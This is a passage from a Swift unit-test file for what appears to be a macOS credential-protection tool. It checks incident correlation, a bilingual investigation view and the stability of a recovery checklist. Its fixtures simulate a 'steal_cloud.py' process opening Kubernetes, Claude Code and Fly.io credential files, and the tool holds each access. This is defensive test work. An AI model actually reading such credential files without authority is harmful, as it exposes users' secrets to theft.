            .appendingPathComponent("ThieftBlock-RespUI-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let coordinator = ProtectionCoordinator(
            homeDirectory: tempDir.path,
            storageDirectory: tempDir.appendingPathComponent("storage", isDirectory: true),
            autoStartMonitoring: false
        )
        let previousLang = coordinator.appLanguage
        defer { coordinator.appLanguage = previousLang }

        let feed = makeMultiStageBurst()
        let incident = try XCTUnwrap(IncidentCorrelator.correlate(events: feed).first)

        let window = NSWindow(
            contentRect: NSRect(x: 0, y: 0, width: 900, height: 680),
            styleMask: [.borderless],
            backing: .buffered,
            defer: false
        )
        defer { window.contentView = nil }

        for pref in [AppLanguage.english, .polish] {
            coordinator.appLanguage = pref
            let view = IncidentInvestigationView(
                coordinator: coordinator,
                incident: incident,
                status: .open,
                onSelectEvent: { _ in },
                onNavigateTab: { _ in },
                onClose: {}
            )
            let host = NSHostingView(rootView: view)
            window.contentView = host
            try await Task.sleep(for: .milliseconds(100))
            host.layoutSubtreeIfNeeded()
        }

        XCTAssertTrue(coordinator.trustRules.isEmpty)
    }

    @MainActor
    func testCloudKubeRecoveryAdvisorAndStableChecklistAcrossAppendedBurstEvents() throws {
        let tempDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("ThieftBlock-ChecklistStable-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let coordinator = ProtectionCoordinator(
            homeDirectory: tempDir.path,
            storageDirectory: tempDir.appendingPathComponent("storage", isDirectory: true),
            autoStartMonitoring: false
        )

        let baseTime = Date()
        let actor = ProcessInfoRecord(
            pid: 7400,
            executablePath: "/usr/bin/python3",
            processName: "python3",
            arguments: ["python3", "steal_cloud.py"],
            codeSignature: appleSig,
            startTimeMicroseconds: 1_766_800_000_000_000
        )

        // 1. Real catalog vault ID `shell.cloudkube` triggers `.rotateCloudAndTokens` recovery guidance
        let ev1 = AccessEvent(
            timestamp: baseTime,
            actor: actor,
            vaultID: "shell.cloudkube",
            vaultName: "Kubernetes & GCloud (.kube / gcloud)",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/.kube/config",
            operation: "open file observed",
            verdict: .held,
            threatKind: .unauthorizedVaultAccess,
            reason: "python3 is not an authorized owner of Kubernetes & GCloud (.kube / gcloud).",
            detectionLayer: "VNode/libproc",
            intervention: .suspended
        )
        let ev2 = AccessEvent(
            timestamp: baseTime.addingTimeInterval(2),
            actor: actor,
            vaultID: "shell.ai_agents",
            vaultName: "AI Coding & Model Tokens (Claude Code / Codex / HuggingFace)",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/.claude/.credentials.json",
            operation: "open file observed",
            verdict: .held,
            threatKind: .unauthorizedVaultAccess,
            reason: "python3 is not an authorized owner of AI Coding & Model Tokens.",
            detectionLayer: "VNode/libproc",
            intervention: .suspended
        )
        coordinator.ingestDetectedEvent(ev1)
        coordinator.ingestDetectedEvent(ev2)

        let initialIncident = try XCTUnwrap(IncidentCorrelator.correlate(events: coordinator.accessLog).first)
        let investigation = IncidentInvestigation(incident: initialIncident)
        let cloudStep = try XCTUnwrap(investigation.recoverySteps.first { $0.kind == .rotateCloudAndTokens })
        XCTAssertTrue(cloudStep.detail(lang: .english).contains("Kubernetes & GCloud"))

        // 2. Check off recovery step on the open incident, then ingest a new event joining the same burst:
        //    checked steps MUST remain intact because checklist keys anchor to `incident.stableChecklistKey`!
        coordinator.setRecoveryCheck(cloudStep.id, completed: true, for: initialIncident)
        XCTAssertTrue(coordinator.checkedRecoverySteps(for: initialIncident).contains(cloudStep.id))

        let ev3 = AccessEvent(
            timestamp: baseTime.addingTimeInterval(5),
            actor: actor,
            vaultID: "shell.cloud_clis",
            vaultName: "Cloud & Serverless CLI Tokens",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/.fly/config.yml",
            operation: "open file observed",
            verdict: .held,
            threatKind: .unauthorizedVaultAccess,
            reason: "python3 is not an authorized owner of Cloud & Serverless CLI Tokens.",
            detectionLayer: "VNode/libproc",
            intervention: .suspended
        )
        coordinator.ingestDetectedEvent(ev3)

        let expandedIncident = try XCTUnwrap(IncidentCorrelator.correlate(events: coordinator.accessLog).first)
        XCTAssertEqual(expandedIncident.events.count, 3)
        XCTAssertEqual(expandedIncident.id, initialIncident.id)
        XCTAssertTrue(
            coordinator.checkedRecoverySteps(for: expandedIncident).contains(cloudStep.id),
            "Appending a new event to an active incident must not wipe checked recovery steps."
        )
    }
}
